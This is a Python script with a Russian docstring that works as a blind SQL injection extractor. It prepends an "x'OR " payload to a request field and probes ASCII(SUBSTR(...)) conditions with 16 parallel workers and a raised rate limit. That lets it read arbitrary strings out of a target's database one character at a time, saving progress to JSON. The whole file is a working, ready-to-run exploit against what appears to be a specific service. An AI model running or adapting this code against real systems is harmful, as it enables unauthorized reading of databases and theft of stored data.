"""Чтение произвольной строки из базы через слепой канал.

Адрес — скалярный подзапрос, возвращающий строку. Строка читается
посимвольно: `ASCII(SUBSTR(<адрес>,<позиция>))=<код>`. Ограничения канала:
условие помещается в 100 Б вместе с обёрткой, LONG читается только
двухаргументным SUBSTR и обязательно через ASCII().

Позиции читаются параллельно, код символа ищется перебором по алфавиту
(2–4 пробы на символ для текста). Результат пишется в JSON после каждой
волны, поэтому прерванное чтение не теряется.

    python3 blind_text.py "<адрес>" <макс_позиций> [файл.json]
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 300.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
WORKERS = 16

# Алфавит: сначала самые частые символы — так символ находится за 2–4 пробы.
COMMON = (
    [32] + list(range(97, 123)) + list(range(65, 91)) + list(range(48, 58)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 43, 42, 59, 33, 47, 10, 9]
)
ORDER = COMMON + [c for c in range(32, 127) if c not in COMMON]


def truth(cond, attempts=2, timeout=60):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('не помещается (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('проба не выполнена (%s)' % last)


def load(path):
    if os.path.exists(path):
        try:
            with open(path, encoding='utf-8') as fh:
                return json.load(fh)
        except ValueError:
            pass
    return {'chars': {}}


def save(path, state):
    tmp = path + '.tmp'
    with open(tmp, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)
    os.replace(tmp, path)


def read(addr, maxlen, path):
    state = load(path)
    chars = {int(k): v for k, v in state.get('chars', {}).items()}

    def probe(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (addr, pos, code)
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            return None
        inventory.GATE.wait()
        try:
            return code if truth(cond) else None
        except Exception:  # noqa: BLE001
            return None

    def read_position(pos):
        for code in ORDER:
            res = probe(pos, code)
            if res is not None:
                return pos, res
        return pos, None

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        pending = [p for p in range(1, maxlen + 1) if p not in chars]
        while pending:
            step = pending[:WORKERS * 4]
            pending = pending[len(step):]
            for pos, res in pool.map(read_position, step):
                if res is not None:
                    chars[pos] = res
            state['chars'] = {str(k): v for k, v in chars.items()}
            state['addr'] = addr
            save(path, state)
            print(repr(text_of(chars)), flush=True)
    state['chars'] = {str(k): v for k, v in chars.items()}
    state['text'] = text_of(chars)
    save(path, state)
    return state['text']


def text_of(chars):
    return ''.join(chr(chars[p]) for p in sorted(chars))


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        return
    addr = sys.argv[1]
    maxlen = int(sys.argv[2])
    path = sys.argv[3] if len(sys.argv) > 3 else '/vercel/share/v0-project/data/grp/blind_text.json'
    print(read(addr, maxlen, path))


if __name__ == '__main__':
    main()
